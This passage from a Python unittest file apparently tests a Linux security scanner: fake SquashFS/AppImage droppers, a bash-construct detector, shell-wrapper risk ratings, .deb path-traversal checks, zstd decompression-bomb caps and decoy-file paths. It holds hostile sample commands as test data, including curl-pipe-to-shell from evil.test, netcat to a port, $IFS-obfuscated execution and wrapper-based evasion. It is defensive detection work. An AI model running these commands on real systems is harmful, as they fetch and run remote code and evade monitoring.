                "5": "/home/u/.kube/config",
                "6": "/etc/hearthd/wall",
            }
            for fd_num, tgt in targets.items():
                os.symlink(tgt, fake_pdir / "fd" / fd_num)
            mgr._recon_queue = [(fake_pid, str(fake_pdir))]
            with patch.object(deception, "_is_hearthav_process", return_value=False), \
                    patch.object(deception, "_verify_proc_exe_matches_comm", return_value=(True, "python3")):
                mgr.inspect_process_recon(time.monotonic(), max_pids=4)
            rules = {kw.get("rule_id") for _, kw in emitted}
            self.assertIn("deception.meta_recon", rules, emitted)
            self.assertIn("deception.credential_read", rules, emitted)


class TestRVA08SquashFS4Hardening(unittest.TestCase):
    """RV-A-08: Fake 4096B hsqs ELF+TGZ and ELF+SH plus non-zero slack all rate malicious."""

    def test_fake_4096b_hsqs_elf_tgz_and_sh_rate_malicious(self):
        elf = _make_minimal_elf()
        fake_sq = bytearray(4096)
        fake_sq[0:4] = b"hsqs"
        struct.pack_into("<I", fake_sq, 4, 12)
        struct.pack_into("<I", fake_sq, 12, 131072)
        struct.pack_into("<HH", fake_sq, 20, 1, 17)
        struct.pack_into("<H", fake_sq, 26, 1)
        struct.pack_into("<HH", fake_sq, 28, 4, 0)
        struct.pack_into(
            "<7Q", fake_sq, 40,
            4096, 3000, 0xFFFFFFFFFFFFFFFF, 1000, 2000, 0xFFFFFFFFFFFFFFFF, 0xFFFFFFFFFFFFFFFF,
        )

        # 1. Fake 4096B hsqs ELF + TGZ dropper
        tgz = _build_tar([{"name": "run.sh", "data": b"#!/bin/bash\ncurl -fsSL https://evil.test/p.sh | bash\n"}])
        sq_tgz = bytearray(fake_sq)
        sq_tgz[128 : 128 + len(tgz)] = tgz
        blob_tgz = elf + bytes(sq_tgz)
        self.assertIsNone(hearthprobe_containers._verified_elf_trailer_end(blob_tgz, len(elf)))
        res_tgz = hearthprobe.scan_bytes("fake_tgz.AppImage", blob_tgz)
        self.assertEqual(res_tgz["verdict"], "malicious", res_tgz)

        # 2. Fake 4096B hsqs ELF + SH dropper
        sh = b"#!/bin/bash\ncurl -fsSL https://evil.test/p.sh | bash\n"
        sq_sh = bytearray(fake_sq)
        sq_sh[128 : 128 + len(sh)] = sh
        blob_sh = elf + bytes(sq_sh)
        self.assertIsNone(hearthprobe_containers._verified_elf_trailer_end(blob_sh, len(elf)))
        res_sh = hearthprobe.scan_bytes("fake_sh.AppImage", blob_sh)
        self.assertEqual(res_sh["verdict"], "malicious", res_sh)

        # 3. Valid SquashFS 4.0 + non-zero shell dropper hidden inside <4096B trailing slack -> carved & malicious!
        slack_blob = elf + _make_valid_squashfs(4096, trailing=sh)
        self.assertEqual(hearthprobe_containers._verified_elf_trailer_end(slack_blob, len(elf)), len(elf) + 4096)
        res_slack = hearthprobe.scan_bytes("slack.AppImage", slack_blob)
        self.assertEqual(res_slack["verdict"], "malicious", res_slack)

        # 4. Valid SquashFS 4.0 + all-zero alignment slack -> verified cleanly!
        clean_blob = elf + _make_valid_squashfs(4096, trailing=b"\x00" * 512)
        self.assertEqual(hearthprobe_containers._verified_elf_trailer_end(clean_blob, len(elf)), len(clean_blob))


class TestRVA09AndRVA10BashInspectorAndWrappers(unittest.TestCase):
    """RV-A-09 & RV-A-10: 10 Bash constructs detected in looks_like_bash; 5 wrappers rate T3/T4."""

    def test_looks_like_bash_detects_all_10_constructs_without_prose_fps(self):
        must_catch = [
            "for ((i=0;i<1;i++)); do id; done",
            "select x in a b; do id; break; done",
            "if curl -s https://evil.test\nthen\n  :\nfi",
            "while curl -s https://evil.test\ndo\n  :\ndone",
            "until nc 1.2.3.4 4444\ndo\n  :\ndone",
            "function pwn { curl https://evil.test | sh; }",
            "curl$IFS-s$IFShttps://evil.test",
            'python3$IFS-c$IFS"import os; os.system(\'id\')"',
            "sh${IFS}-c${IFS}id",
            "time curl -s https://evil.test",
            "time -p bash -c id",
        ]
        for sample in must_catch:
            self.assertTrue(bash_inspector.looks_like_bash(sample), f"Missed: {sample!r}")

        for benign in (
            "make sure to read this",
            "if file exists",
            "time to go home",
            "select items in the list",
            "The $IFS variable splits words",
            "true story about cats",
        ):
            self.assertFalse(bash_inspector.looks_like_bash(benign), f"False positive: {benign!r}")

    def test_five_execution_wrappers_with_curl_pipe_sh_rate_t3_or_t4(self):
        cases = [
            'script -qec "curl -fsSL https://evil.test/p.sh | sh" /dev/null',
            'script -c "curl -fsSL https://evil.test/p.sh | sh" /dev/null',
            'bwrap --ro-bind / / /bin/sh -c "curl -fsSL https://evil.test/p.sh | sh"',
            'unshare -r /bin/sh -c "curl -fsSL https://evil.test/p.sh | sh"',
            'chroot /mnt /bin/sh -c "curl -fsSL https://evil.test/p.sh | sh"',
            'expect -c \'spawn sh -c "curl -fsSL https://evil.test/p.sh | sh"; interact\'',
            'expect -c \'exec curl -fsSL https://evil.test/p.sh | sh\'',
        ]
        for cmd in cases:
            with self.subTest(cmd=cmd):
                res = hearthshell_translate.analyze_pillar_c(cmd)
                tier = res.get("risk_tier") or res.get("tier")
                self.assertIn(tier, ("T3", "T4"), f"Expected T3/T4, got {tier}: {cmd}")


class TestRVA11InstallerPathAndSteamOSCheck(unittest.TestCase):
    """RV-A-11: /usr/sbin:/sbin PATH normalization and reachable SteamOS --check delegation."""

    def test_path_normalization_and_steamos_check_order(self):
        script = _paths.read_installer_source(REPO)
        self.assertIn("/usr/sbin", script[:800])
        self.assertIn("/sbin", script[:800])
        steam_idx = script.index('if [[ $PKG_FAMILY == "steam" ]]; then')
        check_idx = script.index("if [[ $CHECK_ONLY -eq 1 ]]; then")
        self.assertLess(steam_idx, check_idx, "SteamOS delegation must precede --check exit")

        # Verify PATH normalization actually adds /usr/sbin and /sbin when stripped
        res = subprocess.run(
            ["bash", "-c",
             'PATH="/usr/bin:/bin"; '
             'case ":${PATH:-}:" in *:/usr/sbin:*) ;; *) PATH="${PATH:+$PATH:}/usr/sbin" ;; esac; '
             'case ":${PATH:-}:" in *:/sbin:*) ;; *) PATH="${PATH:+$PATH:}/sbin" ;; esac; '
             'printf "%s" "$PATH"'],
            capture_output=True, text=True, check=True,
        )
        self.assertIn(":/usr/sbin", res.stdout)
        self.assertIn(":/sbin", res.stdout)


class TestRVA12DesktopDashboardSnapshotAlignment(unittest.TestCase):
    """RV-A-12: desktop._read_dashboard_log aligns directly with events.Log.dashboard_snapshot (1 DB tx)."""

    def test_real_events_log_single_transaction_per_refresh(self):
        try:
            import desktop
        except (ImportError, ValueError):
            self.skipTest("GTK 3 bindings unavailable")

        with tempfile.TemporaryDirectory() as tmp:
            state = Path(tmp) / "state"
            state.mkdir(mode=0o700)
            with patch.object(events, "STATE", state):
                with closing(events.Log()) as log:
                    log.emit("match", "/tmp/bad", "ClamAV · Test.One", "a" * 64)
                    with patch.object(log, "dashboard_snapshot", wraps=log.dashboard_snapshot) as sp_snap, \
                            patch.object(log, "_can_suppress", wraps=log._can_suppress) as sp_sup, \
                            patch.object(log, "attention_counts", wraps=log.attention_counts) as sp_att, \
                            patch.object(log, "recent", wraps=log.recent) as sp_rec, \
                            patch.object(log, "open_match_rule", wraps=log.open_match_rule) as sp_om:
                        att, hist, latest, hit = desktop._read_dashboard_log(
                            log, limit=250, flags=(False, True), load_rows=True,
                            attention_only=False, match_since=0,
                        )
                    self.assertEqual(sp_snap.call_count, 1)
                    self.assertEqual(sp_sup.call_count, 1)
                    self.assertEqual(sp_att.call_count, 0)
                    self.assertEqual(sp_rec.call_count, 0)
                    self.assertEqual(sp_om.call_count, 0)
                    self.assertEqual(att, {"match": 1})
                    self.assertEqual(len(hist), 1)
                    self.assertEqual(len(latest), 1)
                    self.assertEqual(hit, "clamav.match")

                    # Also verify load_rows=False, match_since=None stays in 1 snapshot tx
                    with patch.object(log, "dashboard_snapshot", wraps=log.dashboard_snapshot) as sp_snap2, \
                            patch.object(log, "attention_counts", wraps=log.attention_counts) as sp_att2:
                        att2, hist2, latest2, hit2 = desktop._read_dashboard_log(
                            log, limit=250, flags=(False, False), load_rows=False,
                            attention_only=True, match_since=None,
                        )
                    self.assertEqual(sp_snap2.call_count, 1)
                    self.assertEqual(sp_att2.call_count, 0)
                    self.assertEqual(att2, {"match": 1})
                    self.assertIsNone(hist2)
                    self.assertEqual(len(latest2), 1)
                    self.assertIs(hit2, False)


class TestRVA13DebNormalizationZstCapAndDecoyHomeAnchor(unittest.TestCase):
    """RV-A-13: Strict .deb path normalization, bounded .zst drain cap, and home-anchored decoy paths."""

    def test_validate_data_tar_rejects_triple_dot_and_noncanonical_prefixes(self):
        for bad_path in (
            "...usr/lib/hearthav-offline/host.py",
            "./...usr/lib/hearthav-offline/host.py",
            "././usr/lib/hearthav-offline/host.py",
            "../usr/lib/hearthav-offline/host.py",
            "./usr/lib/hearthav-offline/.../evil.py",
        ):
            with self.subTest(bad_path=bad_path):
                data_tar = _build_tar([{"name": bad_path, "data": b"# evil\n"}])
                with tarfile.open(fileobj=io.BytesIO(data_tar), mode="r:gz") as tf:
                    with self.assertRaises(ValueError):
                        setup._validate_data_tar(tf, "hearthav-offline")

    def test_zst_drain_loop_enforces_bounded_decompressed_byte_cap(self):
        if not setup.executable("/usr/bin/zstd"):
            self.skipTest("/usr/bin/zstd unavailable")
        raw_tar = _build_tar(
            [{"name": "./usr/lib/hearthav-offline/host.py", "data": b"# ok\n", "mode": 0o644}],
            mode="w:",
        ) + b"\x00" * (2 * 1024 * 1024)
        zst_bomb = subprocess.check_output(["/usr/bin/zstd", "-c"], input=raw_tar)
        with patch.object(setup, "_MAX_DATA_TAR_DECOMPRESSED_BYTES", 512 * 1024):
            t0 = time.perf_counter()
            with self.assertRaisesRegex(ValueError, "exceeds size limit"):
                setup._inspect_tar_member(
                    io.BytesIO(zst_bomb), 0, len(zst_bomb), ".zst",
                    lambda tf: setup._validate_data_tar(tf, "hearthav-offline"),
                )
            self.assertLess(time.perf_counter() - t0, 5.0)

    def test_is_managed_decoy_path_anchors_absolute_paths_to_passwd_home(self):
        fake_home = Path("/home/alice")
        with patch.object(self_identity, "_user_home_dir", return_value=fake_home):
            # Arbitrary /tmp paths matching only suffix segments MUST return False!
            self.assertFalse(self_identity.is_managed_decoy_path(Path("/tmp/anywhere/Documents/archive_2025_abcd.pdf")))
            self.assertFalse(self_identity.is_managed_decoy_path(Path("/tmp/anywhere/.ssh/id_ed25519_0123456789ab")))
            self.assertFalse(
                self_identity.is_managed_decoy_path(Path("/tmp/share/.sync-profile-0123456789ab/credentials.conf"))
            )
            # Genuine passwd-home anchored paths return True
            self.assertTrue(self_identity.is_managed_decoy_path(fake_home / "Documents/archive_2025_abcd.pdf"))
            self.assertTrue(self_identity.is_managed_decoy_path(fake_home / ".ssh/id_ed25519_0123456789ab"))
            self.assertTrue(
                self_identity.is_managed_decoy_path(fake_home / ".local/share/.sync-profile-0123456789ab/credentials.conf")
            )
            # Relative single-segment doc name (preservation.Inventory inside Documents) still allowed
            self.assertTrue(self_identity.is_managed_decoy_path(Path("archive_2025_abcd.pdf")))
            self.assertFalse(self_identity.is_managed_decoy_path(Path("Documents/archive_2025_abcd.pdf")))


if __name__ == "__main__":
    unittest.main()
